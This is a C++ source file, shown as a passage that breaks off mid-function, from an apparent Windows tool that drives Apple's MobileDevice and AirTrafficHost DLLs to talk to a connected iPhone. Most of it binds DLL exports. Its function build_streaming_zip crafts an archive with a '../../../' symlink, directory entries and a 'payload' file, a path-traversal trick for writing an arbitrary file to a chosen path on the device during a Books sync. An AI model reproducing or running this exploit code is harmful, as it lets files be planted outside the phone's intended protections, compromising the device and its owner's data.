#include "airtraffic.hpp"
#include "util.hpp"

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif
#include <windows.h>

#include <algorithm>
#include <chrono>
#include <cstring>
#include <cstdlib>
#include <filesystem>
#include <iomanip>
#include <mutex>
#include <random>
#include <sstream>
#include <thread>
#include <utility>
#include <vector>

namespace fs = std::filesystem;

namespace ng {
namespace airtraffic {

namespace {

typedef void* AMDeviceRef;
typedef void* AMDeviceNotificationRef;
typedef void* AMDServiceConnectionRef;
typedef void* AFCConnectionRef;
typedef void* AFCFileRef;
typedef void* AFCDirectoryRef;
typedef void* AFCKeyValueRef;

typedef void* CFTypeRef;
typedef void* CFStringRef;
typedef void* CFDictionaryRef;
typedef void* CFArrayRef;
typedef void* CFDataRef;
typedef void* CFNumberRef;
typedef void* CFUUIDRef;

typedef void* ATHostConnectionRef;

typedef struct {
    AMDeviceRef device;
    unsigned int message;
} AMDeviceNotificationCallbackInfo;

typedef void (*AMDeviceNotificationCallback)(AMDeviceNotificationCallbackInfo*, void*);

static int (*pfn_AMDeviceNotificationSubscribeWithOptions)(
    AMDeviceNotificationCallback callback, int unused, unsigned int connectionType,
    void* context, AMDeviceNotificationRef* subscription, CFDictionaryRef options) = nullptr;
static int (*pfn_AMDeviceNotificationSubscribe)(
    AMDeviceNotificationCallback callback, unsigned int unused0, unsigned int unused1,
    void* context, AMDeviceNotificationRef* subscription) = nullptr;
static int (*pfn_AMDeviceNotificationUnsubscribe)(AMDeviceNotificationRef subscription) = nullptr;
static CFStringRef (*pfn_AMDeviceCopyDeviceIdentifier)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceGetInterfaceType)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceConnect)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceDisconnect)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceIsPaired)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceValidatePairing)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDevicePair)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceUnpair)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceStartSession)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceStopSession)(AMDeviceRef device) = nullptr;
static int (*pfn_AMDeviceSecureStartService)(
    AMDeviceRef device, CFStringRef serviceName, CFDictionaryRef options,
    AMDServiceConnectionRef* connection) = nullptr;

static int (*pfn_AMDServiceConnectionGetSocket)(AMDServiceConnectionRef connection) = nullptr;
static void* (*pfn_AMDServiceConnectionGetSecureIOContext)(AMDServiceConnectionRef connection) = nullptr;
static int (*pfn_AMDServiceConnectionInvalidate)(AMDServiceConnectionRef connection) = nullptr;
static int (*pfn_AMDServiceConnectionSend)(AMDServiceConnectionRef connection, const void* bytes, size_t length) = nullptr;
static int (*pfn_AMDServiceConnectionSendMessage)(AMDServiceConnectionRef connection, CFTypeRef message, long long format) = nullptr;
static int (*pfn_AMDServiceConnectionReceiveMessage)(AMDServiceConnectionRef connection, CFTypeRef* message, long long* format) = nullptr;

static int (*pfn_AFCConnectionOpen)(int socket, unsigned int ioTimeout, AFCConnectionRef* connection) = nullptr;
static int (*pfn_AFCConnectionClose)(AFCConnectionRef connection) = nullptr;
static int (*pfn_AFCConnectionSetSecureContext)(AFCConnectionRef connection, void* secureContext) = nullptr;
static int (*pfn_AFCConnectionSetDisposeSecureContextOnInvalidate)(AFCConnectionRef connection, int dispose) = nullptr;
static int (*pfn_AFCConnectionSetIOTimeout)(AFCConnectionRef connection, unsigned int timeout) = nullptr;
static int (*pfn_AFCFileInfoOpen)(AFCConnectionRef connection, const char* path, AFCKeyValueRef* dictionary) = nullptr;
static int (*pfn_AFCKeyValueRead)(AFCKeyValueRef dictionary, char** key, char** value) = nullptr;
static int (*pfn_AFCKeyValueClose)(AFCKeyValueRef dictionary) = nullptr;
static int (*pfn_AFCFileRefOpen)(AFCConnectionRef connection, const char* path, unsigned long long mode, AFCFileRef* file) = nullptr;
static int (*pfn_AFCFileRefRead)(AFCConnectionRef connection, AFCFileRef file, void* bytes, unsigned long long* length) = nullptr;
static int (*pfn_AFCFileRefWrite)(AFCConnectionRef connection, AFCFileRef file, const void* bytes, unsigned long long length) = nullptr;
static int (*pfn_AFCFileRefClose)(AFCConnectionRef connection, AFCFileRef file) = nullptr;
static int (*pfn_AFCDirectoryOpen)(AFCConnectionRef connection, const char* path, AFCDirectoryRef* directory) = nullptr;
static int (*pfn_AFCDirectoryRead)(AFCConnectionRef connection, AFCDirectoryRef directory, char** entry) = nullptr;
static int (*pfn_AFCDirectoryClose)(AFCConnectionRef connection, AFCDirectoryRef directory) = nullptr;
static int (*pfn_AFCDirectoryCreate)(AFCConnectionRef connection, const char* path) = nullptr;
static int (*pfn_AFCRemovePath)(AFCConnectionRef connection, const char* path) = nullptr;

static ATHostConnectionRef (*pfn_ATHostConnectionCreate)(CFStringRef deviceIdentifier) = nullptr;
static void (*pfn_ATHostConnectionRelease)(ATHostConnectionRef connection) = nullptr;
static void (*pfn_ATHostConnectionSendHostInfo)(ATHostConnectionRef connection, CFDictionaryRef hostInfo) = nullptr;
static void (*pfn_ATHostConnectionSendSyncRequest)(ATHostConnectionRef connection, CFArrayRef dataclasses, CFDictionaryRef anchors, CFDictionaryRef hostInfo) = nullptr;
static void (*pfn_ATHostConnectionSendMetadataSyncFinished)(ATHostConnectionRef connection, CFDictionaryRef syncTypes, CFDictionaryRef anchors) = nullptr;
static void (*pfn_ATHostConnectionSendAssetCompleted)(ATHostConnectionRef connection, CFStringRef assetIdentifier, CFStringRef dataclass, CFStringRef assetPath) = nullptr;
static CFDictionaryRef (*pfn_ATHostConnectionReadMessage)(ATHostConnectionRef connection) = nullptr;
static CFStringRef (*pfn_ATCFMessageGetName)(CFDictionaryRef message) = nullptr;
static CFTypeRef (*pfn_ATCFMessageGetParam)(CFDictionaryRef message, CFStringRef key) = nullptr;

static CFStringRef (*pfn_CFStringCreateWithCString)(void* alloc, const char* cStr, unsigned int encoding) = nullptr;
static int (*pfn_CFStringGetCString)(CFStringRef theString, char* buffer, long bufferSize, unsigned int encoding) = nullptr;
static int (*pfn_CFEqual)(CFTypeRef cf1, CFTypeRef cf2) = nullptr;
static void (*pfn_CFRelease)(CFTypeRef cf) = nullptr;
static CFTypeRef (*pfn_CFRetain)(CFTypeRef cf) = nullptr;
static void* (*pfn_CFRunLoopGetMain)() = nullptr;
static void (*pfn_CFRunLoopStop)(void* rl) = nullptr;
static int (*pfn_CFRunLoopRunInMode)(void* mode, double seconds, unsigned char returnAfterSourceHandled) = nullptr;
static CFDictionaryRef (*pfn_CFDictionaryCreate)(void* allocator, const void** keys, const void** values, long numValues, const void* keyCallBacks, const void* valueCallBacks) = nullptr;
static CFTypeRef (*pfn_CFDictionaryGetValue)(CFDictionaryRef theDict, const void* key) = nullptr;
static CFArrayRef (*pfn_CFArrayCreate)(void* allocator, const void** values, long numValues, const void* callBacks) = nullptr;
static long (*pfn_CFArrayGetCount)(CFArrayRef theArray) = nullptr;
static const void* (*pfn_CFArrayGetValueAtIndex)(CFArrayRef theArray, long idx) = nullptr;
static CFDataRef (*pfn_CFPropertyListCreateData)(void* allocator, CFTypeRef propertyList, int format, unsigned long options, void** error) = nullptr;
static const uint8_t* (*pfn_CFDataGetBytePtr)(CFDataRef theData) = nullptr;
static long (*pfn_CFDataGetLength)(CFDataRef theData) = nullptr;
static CFNumberRef (*pfn_CFNumberCreate)(void* allocator, int theType, const void* valuePtr) = nullptr;
static CFUUIDRef (*pfn_CFUUIDCreate)(void* alloc) = nullptr;
static CFStringRef (*pfn_CFUUIDCreateString)(void* alloc, CFUUIDRef uuid) = nullptr;

static void* pfn_kCFBooleanTrue = nullptr;
static void* pfn_kCFBooleanFalse = nullptr;
static void* pfn_kCFRunLoopDefaultMode = nullptr;
static void* pfn_kCFTypeDictionaryKeyCallBacks = nullptr;
static void* pfn_kCFTypeDictionaryValueCallBacks = nullptr;
static void* pfn_kCFTypeArrayCallBacks = nullptr;

static HMODULE g_hMobileDevice = nullptr;
static HMODULE g_hAirTrafficHost = nullptr;
static HMODULE g_hCoreFoundation = nullptr;
static bool g_initialized = false;

static std::mutex g_mdMtx;
static AMDeviceRef g_TargetDevice = nullptr;
static CFStringRef g_TargetIdentifier = nullptr;

// Apple MobileDevice lockdown error codes (kAMD*)
static constexpr int kAMDPasswordProtectedError = static_cast<int>(0xE800001A);
static constexpr int kAMDBusyError = static_cast<int>(0xE8000011);
static constexpr int kAMDNotConnectedError = static_cast<int>(0xE800000B);
static constexpr int kAMDSessionActiveError = static_cast<int>(0xE800001D);
static constexpr int kAMDMissingPairRecordError = static_cast<int>(0xE8000025);
static constexpr int kAMDInvalidHostIDError = static_cast<int>(0xE800001C);

static std::string session_error_text(int st) {
    const unsigned u = static_cast<unsigned int>(st);
    if (st == kAMDPasswordProtectedError || u == 0xE800001Au)
        return "Unlock iPhone screen, keep it awake, then retry";
    if (st == kAMDSessionActiveError || st == kAMDBusyError || u == 0xE800001Du || u == 0xE8000011u)
        return "Close 3uTools / iTunes / Finder and retry USB";
    if (st == kAMDNotConnectedError || u == 0xE800000Bu || u == 0xE80000E2u)
        return "USB disconnected. Replug cable and tap Trust";
    if (st == kAMDMissingPairRecordError || st == kAMDInvalidHostIDError || u == 0xE8000014u)
        return "Tap Trust This Computer, then click Repair USB";
    return "Unlock iPhone, tap Trust, close 3uTools/iTunes, then retry";
}

static fs::path get_exe_dir() {
    wchar_t buf[MAX_PATH]{};
    GetModuleFileNameW(nullptr, buf, MAX_PATH);
    return fs::path(buf).parent_path();
}

static bool init_dlls() {
    if (g_initialized) return true;

    fs::path exeDir = get_exe_dir();
    std::vector<fs::path> searchPaths = {
        exeDir / L"amds",
        exeDir / L"tools" / L"amds",
        exeDir,
        L"C:\\Program Files\\Common Files\\Apple\\Mobile Device Support",
        L"C:\\Program Files (x86)\\Common Files\\Apple\\Mobile Device Support",
    };

    fs::path foundDir;
    std::error_code ec;
    for (const auto& dir : searchPaths) {
        if (fs::exists(dir / L"MobileDevice.dll", ec)) {
            foundDir = dir;
            break;
        }
    }
    if (foundDir.empty()) {
        log("[!] MobileDevice.dll not found (install iTunes / Apple Devices or place AMDS DLLs in amds/)");
        return false;
    }

    SetDllDirectoryW(foundDir.c_str());
    g_hCoreFoundation = LoadLibraryW((foundDir / L"CoreFoundation.dll").c_str());
    if (!g_hCoreFoundation) g_hCoreFoundation = LoadLibraryW(L"CoreFoundation.dll");
    g_hMobileDevice = LoadLibraryW((foundDir / L"MobileDevice.dll").c_str());
    if (!g_hMobileDevice) g_hMobileDevice = LoadLibraryW(L"MobileDevice.dll");
    g_hAirTrafficHost = LoadLibraryW((foundDir / L"AirTrafficHost.dll").c_str());
    if (!g_hAirTrafficHost) g_hAirTrafficHost = LoadLibraryW(L"AirTrafficHost.dll");

    if (!g_hCoreFoundation || !g_hMobileDevice || !g_hAirTrafficHost) {
        log("[!] Failed to load Apple CoreFoundation/MobileDevice/AirTrafficHost DLLs");
        return false;
    }

    pfn_CFStringCreateWithCString = (decltype(pfn_CFStringCreateWithCString))GetProcAddress(g_hCoreFoundation, "CFStringCreateWithCString");
    pfn_CFStringGetCString = (decltype(pfn_CFStringGetCString))GetProcAddress(g_hCoreFoundation, "CFStringGetCString");
    pfn_CFEqual = (decltype(pfn_CFEqual))GetProcAddress(g_hCoreFoundation, "CFEqual");
    pfn_CFRelease = (decltype(pfn_CFRelease))GetProcAddress(g_hCoreFoundation, "CFRelease");
    pfn_CFRetain = (decltype(pfn_CFRetain))GetProcAddress(g_hCoreFoundation, "CFRetain");
    pfn_CFRunLoopGetMain = (decltype(pfn_CFRunLoopGetMain))GetProcAddress(g_hCoreFoundation, "CFRunLoopGetMain");
    pfn_CFRunLoopStop = (decltype(pfn_CFRunLoopStop))GetProcAddress(g_hCoreFoundation, "CFRunLoopStop");
    pfn_CFRunLoopRunInMode = (decltype(pfn_CFRunLoopRunInMode))GetProcAddress(g_hCoreFoundation, "CFRunLoopRunInMode");
    pfn_CFDictionaryCreate = (decltype(pfn_CFDictionaryCreate))GetProcAddress(g_hCoreFoundation, "CFDictionaryCreate");
    pfn_CFDictionaryGetValue = (decltype(pfn_CFDictionaryGetValue))GetProcAddress(g_hCoreFoundation, "CFDictionaryGetValue");
    pfn_CFArrayCreate = (decltype(pfn_CFArrayCreate))GetProcAddress(g_hCoreFoundation, "CFArrayCreate");
    pfn_CFArrayGetCount = (decltype(pfn_CFArrayGetCount))GetProcAddress(g_hCoreFoundation, "CFArrayGetCount");
    pfn_CFArrayGetValueAtIndex = (decltype(pfn_CFArrayGetValueAtIndex))GetProcAddress(g_hCoreFoundation, "CFArrayGetValueAtIndex");
    pfn_CFPropertyListCreateData = (decltype(pfn_CFPropertyListCreateData))GetProcAddress(g_hCoreFoundation, "CFPropertyListCreateData");
    pfn_CFDataGetBytePtr = (decltype(pfn_CFDataGetBytePtr))GetProcAddress(g_hCoreFoundation, "CFDataGetBytePtr");
    pfn_CFDataGetLength = (decltype(pfn_CFDataGetLength))GetProcAddress(g_hCoreFoundation, "CFDataGetLength");
    pfn_CFNumberCreate = (decltype(pfn_CFNumberCreate))GetProcAddress(g_hCoreFoundation, "CFNumberCreate");
    pfn_CFUUIDCreate = (decltype(pfn_CFUUIDCreate))GetProcAddress(g_hCoreFoundation, "CFUUIDCreate");
    pfn_CFUUIDCreateString = (decltype(pfn_CFUUIDCreateString))GetProcAddress(g_hCoreFoundation, "CFUUIDCreateString");

    FARPROC pTrue = GetProcAddress(g_hCoreFoundation, "kCFBooleanTrue");
    pfn_kCFBooleanTrue = pTrue ? *(void**)pTrue : nullptr;
    FARPROC pFalse = GetProcAddress(g_hCoreFoundation, "kCFBooleanFalse");
    pfn_kCFBooleanFalse = pFalse ? *(void**)pFalse : nullptr;
    FARPROC pMode = GetProcAddress(g_hCoreFoundation, "kCFRunLoopDefaultMode");
    pfn_kCFRunLoopDefaultMode = pMode ? *(void**)pMode : nullptr;
    pfn_kCFTypeDictionaryKeyCallBacks = (void*)GetProcAddress(g_hCoreFoundation, "kCFTypeDictionaryKeyCallBacks");
    pfn_kCFTypeDictionaryValueCallBacks = (void*)GetProcAddress(g_hCoreFoundation, "kCFTypeDictionaryValueCallBacks");
    pfn_kCFTypeArrayCallBacks = (void*)GetProcAddress(g_hCoreFoundation, "kCFTypeArrayCallBacks");

    pfn_AMDeviceNotificationSubscribeWithOptions = (decltype(pfn_AMDeviceNotificationSubscribeWithOptions))GetProcAddress(g_hMobileDevice, "AMDeviceNotificationSubscribeWithOptions");
    pfn_AMDeviceNotificationSubscribe = (decltype(pfn_AMDeviceNotificationSubscribe))GetProcAddress(g_hMobileDevice, "AMDeviceNotificationSubscribe");
    pfn_AMDeviceNotificationUnsubscribe = (decltype(pfn_AMDeviceNotificationUnsubscribe))GetProcAddress(g_hMobileDevice, "AMDeviceNotificationUnsubscribe");
    pfn_AMDeviceCopyDeviceIdentifier = (decltype(pfn_AMDeviceCopyDeviceIdentifier))GetProcAddress(g_hMobileDevice, "AMDeviceCopyDeviceIdentifier");
    pfn_AMDeviceGetInterfaceType = (decltype(pfn_AMDeviceGetInterfaceType))GetProcAddress(g_hMobileDevice, "AMDeviceGetInterfaceType");
    pfn_AMDeviceConnect = (decltype(pfn_AMDeviceConnect))GetProcAddress(g_hMobileDevice, "AMDeviceConnect");
    pfn_AMDeviceDisconnect = (decltype(pfn_AMDeviceDisconnect))GetProcAddress(g_hMobileDevice, "AMDeviceDisconnect");
    pfn_AMDeviceIsPaired = (decltype(pfn_AMDeviceIsPaired))GetProcAddress(g_hMobileDevice, "AMDeviceIsPaired");
    pfn_AMDeviceValidatePairing = (decltype(pfn_AMDeviceValidatePairing))GetProcAddress(g_hMobileDevice, "AMDeviceValidatePairing");
    pfn_AMDevicePair = (decltype(pfn_AMDevicePair))GetProcAddress(g_hMobileDevice, "AMDevicePair");
    pfn_AMDeviceUnpair = (decltype(pfn_AMDeviceUnpair))GetProcAddress(g_hMobileDevice, "AMDeviceUnpair");
    pfn_AMDeviceStartSession = (decltype(pfn_AMDeviceStartSession))GetProcAddress(g_hMobileDevice, "AMDeviceStartSession");
    pfn_AMDeviceStopSession = (decltype(pfn_AMDeviceStopSession))GetProcAddress(g_hMobileDevice, "AMDeviceStopSession");
    pfn_AMDeviceSecureStartService = (decltype(pfn_AMDeviceSecureStartService))GetProcAddress(g_hMobileDevice, "AMDeviceSecureStartService");
    pfn_AMDServiceConnectionGetSocket = (decltype(pfn_AMDServiceConnectionGetSocket))GetProcAddress(g_hMobileDevice, "AMDServiceConnectionGetSocket");
    pfn_AMDServiceConnectionGetSecureIOContext = (decltype(pfn_AMDServiceConnectionGetSecureIOContext))GetProcAddress(g_hMobileDevice, "AMDServiceConnectionGetSecureIOContext");
    pfn_AMDServiceConnectionInvalidate = (decltype(pfn_AMDServiceConnectionInvalidate))GetProcAddress(g_hMobileDevice, "AMDServiceConnectionInvalidate");
    pfn_AMDServiceConnectionSend = (decltype(pfn_AMDServiceConnectionSend))GetProcAddress(g_hMobileDevice, "AMDServiceConnectionSend");
    pfn_AMDServiceConnectionSendMessage = (decltype(pfn_AMDServiceConnectionSendMessage))GetProcAddress(g_hMobileDevice, "AMDServiceConnectionSendMessage");
    pfn_AMDServiceConnectionReceiveMessage = (decltype(pfn_AMDServiceConnectionReceiveMessage))GetProcAddress(g_hMobileDevice, "AMDServiceConnectionReceiveMessage");

    pfn_AFCConnectionOpen = (decltype(pfn_AFCConnectionOpen))GetProcAddress(g_hMobileDevice, "AFCConnectionOpen");
    pfn_AFCConnectionClose = (decltype(pfn_AFCConnectionClose))GetProcAddress(g_hMobileDevice, "AFCConnectionClose");
    pfn_AFCConnectionSetSecureContext = (decltype(pfn_AFCConnectionSetSecureContext))GetProcAddress(g_hMobileDevice, "AFCConnectionSetSecureContext");
    pfn_AFCConnectionSetDisposeSecureContextOnInvalidate = (decltype(pfn_AFCConnectionSetDisposeSecureContextOnInvalidate))GetProcAddress(g_hMobileDevice, "AFCConnectionSetDisposeSecureContextOnInvalidate");
    pfn_AFCConnectionSetIOTimeout = (decltype(pfn_AFCConnectionSetIOTimeout))GetProcAddress(g_hMobileDevice, "AFCConnectionSetIOTimeout");
    pfn_AFCFileInfoOpen = (decltype(pfn_AFCFileInfoOpen))GetProcAddress(g_hMobileDevice, "AFCFileInfoOpen");
    pfn_AFCKeyValueRead = (decltype(pfn_AFCKeyValueRead))GetProcAddress(g_hMobileDevice, "AFCKeyValueRead");
    pfn_AFCKeyValueClose = (decltype(pfn_AFCKeyValueClose))GetProcAddress(g_hMobileDevice, "AFCKeyValueClose");
    pfn_AFCFileRefOpen = (decltype(pfn_AFCFileRefOpen))GetProcAddress(g_hMobileDevice, "AFCFileRefOpen");
    pfn_AFCFileRefRead = (decltype(pfn_AFCFileRefRead))GetProcAddress(g_hMobileDevice, "AFCFileRefRead");
    pfn_AFCFileRefWrite = (decltype(pfn_AFCFileRefWrite))GetProcAddress(g_hMobileDevice, "AFCFileRefWrite");
    pfn_AFCFileRefClose = (decltype(pfn_AFCFileRefClose))GetProcAddress(g_hMobileDevice, "AFCFileRefClose");
    pfn_AFCDirectoryOpen = (decltype(pfn_AFCDirectoryOpen))GetProcAddress(g_hMobileDevice, "AFCDirectoryOpen");
    pfn_AFCDirectoryRead = (decltype(pfn_AFCDirectoryRead))GetProcAddress(g_hMobileDevice, "AFCDirectoryRead");
    pfn_AFCDirectoryClose = (decltype(pfn_AFCDirectoryClose))GetProcAddress(g_hMobileDevice, "AFCDirectoryClose");
    pfn_AFCDirectoryCreate = (decltype(pfn_AFCDirectoryCreate))GetProcAddress(g_hMobileDevice, "AFCDirectoryCreate");
    pfn_AFCRemovePath = (decltype(pfn_AFCRemovePath))GetProcAddress(g_hMobileDevice, "AFCRemovePath");

    pfn_ATHostConnectionCreate = (decltype(pfn_ATHostConnectionCreate))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionCreate");
    pfn_ATHostConnectionRelease = (decltype(pfn_ATHostConnectionRelease))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionRelease");
    pfn_ATHostConnectionSendHostInfo = (decltype(pfn_ATHostConnectionSendHostInfo))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionSendHostInfo");
    pfn_ATHostConnectionSendSyncRequest = (decltype(pfn_ATHostConnectionSendSyncRequest))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionSendSyncRequest");
    pfn_ATHostConnectionSendMetadataSyncFinished = (decltype(pfn_ATHostConnectionSendMetadataSyncFinished))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionSendMetadataSyncFinished");
    pfn_ATHostConnectionSendAssetCompleted = (decltype(pfn_ATHostConnectionSendAssetCompleted))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionSendAssetCompleted");
    pfn_ATHostConnectionReadMessage = (decltype(pfn_ATHostConnectionReadMessage))GetProcAddress(g_hAirTrafficHost, "ATHostConnectionReadMessage");
    pfn_ATCFMessageGetName = (decltype(pfn_ATCFMessageGetName))GetProcAddress(g_hAirTrafficHost, "ATCFMessageGetName");
    pfn_ATCFMessageGetParam = (decltype(pfn_ATCFMessageGetParam))GetProcAddress(g_hAirTrafficHost, "ATCFMessageGetParam");

    g_initialized = (pfn_AMDeviceConnect && pfn_ATHostConnectionCreate &&
                     pfn_CFStringCreateWithCString && pfn_kCFRunLoopDefaultMode);
    if (!g_initialized) {
        log("[!] Missing required exports in Apple MobileDevice/AirTrafficHost DLLs");
    }
    return g_initialized;
}

static std::string cf_to_std(CFStringRef str) {
    if (!str || !pfn_CFStringGetCString) return "";
    char buffer[1024]{};
    if (pfn_CFStringGetCString(str, buffer, sizeof(buffer), 0x08000100)) {
        return std::string(buffer);
    }
    return "";
}

static bool manifest_contains(CFDictionaryRef manifest, const std::string& identifier) {
    if (!manifest || !pfn_CFDictionaryGetValue || !pfn_CFArrayGetCount || !pfn_CFArrayGetValueAtIndex) {
        return false;
    }
    CFStringRef kBook = pfn_CFStringCreateWithCString(nullptr, "Book", 0x08000100);
    CFStringRef kAssetID = pfn_CFStringCreateWithCString(nullptr, "AssetID", 0x08000100);
    CFStringRef kIsDownload = pfn_CFStringCreateWithCString(nullptr, "IsDownload", 0x08000100);
    CFStringRef want = pfn_CFStringCreateWithCString(nullptr, identifier.c_str(), 0x08000100);
    CFTypeRef booksRef = const_cast<void*>(pfn_CFDictionaryGetValue(manifest, kBook));
    bool found = false;
    if (booksRef && want) {
        CFArrayRef books = (CFArrayRef)booksRef;
        const long n = pfn_CFArrayGetCount(books);
        for (long i = 0; i < n; i++) {
            CFTypeRef entryRef = const_cast<void*>(pfn_CFArrayGetValueAtIndex(books, i));
            if (!entryRef) continue;
            CFTypeRef idRef = const_cast<void*>(pfn_CFDictionaryGetValue((CFDictionaryRef)entryRef, kAssetID));
            CFTypeRef dlRef = const_cast<void*>(pfn_CFDictionaryGetValue((CFDictionaryRef)entryRef, kIsDownload));
            const bool idOk = idRef && pfn_CFEqual && pfn_CFEqual(idRef, want);
            const bool dlOk = dlRef && pfn_kCFBooleanTrue && dlRef == pfn_kCFBooleanTrue;
            if (idOk && dlOk) {
                found = true;
                break;
            }
        }
    }
    if (kBook) pfn_CFRelease(kBook);
    if (kAssetID) pfn_CFRelease(kAssetID);
    if (kIsDownload) pfn_CFRelease(kIsDownload);
    if (want) pfn_CFRelease(want);
    return found;
}

static uint32_t calc_crc32(const uint8_t* data, size_t length) {
    uint32_t crc = 0xFFFFFFFF;
    for (size_t i = 0; i < length; i++) {
        crc ^= data[i];
        for (int j = 0; j < 8; j++) {
            crc = (crc >> 1) ^ ((crc & 1u) ? 0xEDB88320u : 0u);
        }
    }
    return ~crc;
}

static std::string random_hex_token(size_t numBytes) {
    std::random_device rd;
    std::mt19937_64 gen(rd());
    std::uniform_int_distribution<unsigned int> dis(0, 255);
    std::ostringstream ss;
    ss << std::hex << std::setfill('0');
    for (size_t i = 0; i < numBytes; i++) {
        ss << std::setw(2) << dis(gen);
    }
    return ss.str();
}

struct ZipEntry {
    std::string name;
    uint32_t mode;
    std::vector<uint8_t> data;
};

static std::vector<uint8_t> build_streaming_zip(
    const std::string& targetDir,
    const std::vector<uint8_t>& payload
) {
    std::string targetTail = targetDir;
    while (!targetTail.empty() && targetTail.front() == '/') targetTail.erase(targetTail.begin());

    static const uint8_t zipMetadataPlist[] = {
        98, 112, 108, 105, 115, 116, 48, 48, 209, 1, 2, 87, 86, 101, 114, 115, 105, 111, 110, 16, 2, 8, 11, 19,
        0, 0, 0, 0, 0, 0, 1, 1, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 21
    };

    std::vector<ZipEntry> entries;
    entries.push_back({"META-INF/", 0040755, {}});
    entries.push_back({"META-INF/com.apple.ZipMetadata.plist", 0100600,
        std::vector<uint8_t>(std::begin(zipMetadataPlist), std::end(zipMetadataPlist))});
    entries.push_back({"p0/", 0040755, {}});
    entries.push_back({"p0/p1/", 0040755, {}});
    entries.push_back({"p0/p1/p2/", 0040755, {}});

    std::string linkTarget = "../../../" + targetTail;
    entries.push_back({"p0/p1/p2/link", 0120777,
        std::vector<uint8_t>(linkTarget.begin(), linkTarget.end())});

    std::string cursor;
    std::istringstream compStream(targetTail);
    std::string comp;
    while (std::getline(compStream, comp, '/')) {
        if (comp.empty()) continue;
        cursor += comp + "/";
        entries.push_back({cursor, 0040755, {}});
    }
    entries.push_back({"payload", 0100600, payload});

    std::vector<uint8_t> zipBuffer;
    struct CentralDirRecord {
        std::string name;
        uint32_t mode;
        uint32_t crc;
        uint32_t compSize;
        uint32_t uncompSize;
        uint32_t localHeaderOffset;
    };
    std::vector<CentralDirRecord> cdRecords;

    const uint16_t dosTime = (5 << 11);
    const uint16_t dosDate = ((2026 - 1980) << 9) | (9 << 5) | 14;

    for (const auto& entry : entries) {
        CentralDirRecord cdr;
        cdr.name = entry.name;
        cdr.mode = entry.mode;
        cdr.crc = calc_crc32(entry.data.data(), entry.data.size());
        cdr.compSize = static_cast<uint32_t>(entry.data.size());
        cdr.uncompSize = static_cast<uint32_t>(entry.data.size());
        cdr.localHeaderOffset = static_cast<uint32_t>(zipBuffer.size());

        uint8_t extra[6] = {
            0x53, 0x5A, 0x02, 0x00,
            static_cast<uint8_t>(entry.mode & 0xFF),
            static_cast<uint8_t>((entry.mode >> 8) & 0xFF)
        };

        uint8_t lh[30]{};
        lh[0] = 0x50; lh[1] = 0x4b; lh[2] = 0x03; lh[3] = 0x04;
        lh[4] = 20; lh[5] = 0;
        memcpy(&lh[10], &dosTime, 2);
        memcpy(&lh[12], &dosDate, 2);
        memcpy(&lh[14], &cdr.crc, 4);
        memcpy(&lh[18], &cdr.compSize, 4);
        memcpy(&lh[22], &cdr.uncompSize, 4);
        uint16_t nameLen = static_cast<uint16_t>(entry.name.size());
        uint16_t extraLen = sizeof(extra);
        memcpy(&lh[26], &nameLen, 2);
        memcpy(&lh[28], &extraLen, 2);

        zipBuffer.insert(zipBuffer.end(), std::begin(lh), std::end(lh));
        zipBuffer.insert(zipBuffer.end(), entry.name.begin(), entry.name.end());
        zipBuffer.insert(zipBuffer.end(), std::begin(extra), std::end(extra));
        zipBuffer.insert(zipBuffer.end(), entry.data.begin(), entry.data.end());
        cdRecords.push_back(cdr);
    }

    uint32_t cdStartOffset = static_cast<uint32_t>(zipBuffer.size());
    for (const auto& cdr : cdRecords) {
        uint8_t cdh[46]{};
        cdh[0] = 0x50; cdh[1] = 0x4b; cdh[2] = 0x01; cdh[3] = 0x02;
        cdh[4] = 3; cdh[5] = 3;
        cdh[6] = 20; cdh[7] = 0;
        memcpy(&cdh[12], &dosTime, 2);
        memcpy(&cdh[14], &dosDate, 2);
        memcpy(&cdh[16], &cdr.crc, 4);
        memcpy(&cdh[20], &cdr.compSize, 4);
        memcpy(&cdh[24], &cdr.uncompSize, 4);
        uint16_t nameLen = static_cast<uint16_t>(cdr.name.size());
        uint16_t extraLen = 6;
        memcpy(&cdh[28], &nameLen, 2);
        memcpy(&cdh[30], &extraLen, 2);
        uint32_t extAttr = (cdr.mode & 0xFFFF) << 16;
        memcpy(&cdh[38], &extAttr, 4);
        memcpy(&cdh[42], &cdr.localHeaderOffset, 4);

        uint8_t extra[6] = {
            0x53, 0x5A, 0x02, 0x00,
            static_cast<uint8_t>(cdr.mode & 0xFF),
            static_cast<uint8_t>((cdr.mode >> 8) & 0xFF)
        };
        zipBuffer.insert(zipBuffer.end(), std::begin(cdh), std::end(cdh));
        zipBuffer.insert(zipBuffer.end(), cdr.name.begin(), cdr.name.end());
        zipBuffer.insert(zipBuffer.end(), std::begin(extra), std::end(extra));
    }

    uint32_t cdSize = static_cast<uint32_t>(zipBuffer.size()) - cdStartOffset;
    uint16_t cdCount = static_cast<uint16_t>(cdRecords.size());
    uint8_t eocd[22]{};
    eocd[0] = 0x50; eocd[1] = 0x4b; eocd[2] = 0x05; eocd[3] = 0x06;
    memcpy(&eocd[8], &cdCount, 2);
    memcpy(&eocd[10], &cdCount, 2);
    memcpy(&eocd[12], &cdSize, 4);
    memcpy(&eocd[16], &cdStartOffset, 4);
    zipBuffer.insert(zipBuffer.end(), std::begin(eocd), std::end(eocd));
    return zipBuffer;
}

static std::vector<uint8_t> build_books_binary_plist(const std::vector<std::string>& identifiers) {
    std::vector<uint8_t> result;
    if (!pfn_CFDictionaryCreate || !pfn_CFArrayCreate || !pfn_CFPropertyListCreateData) return result;

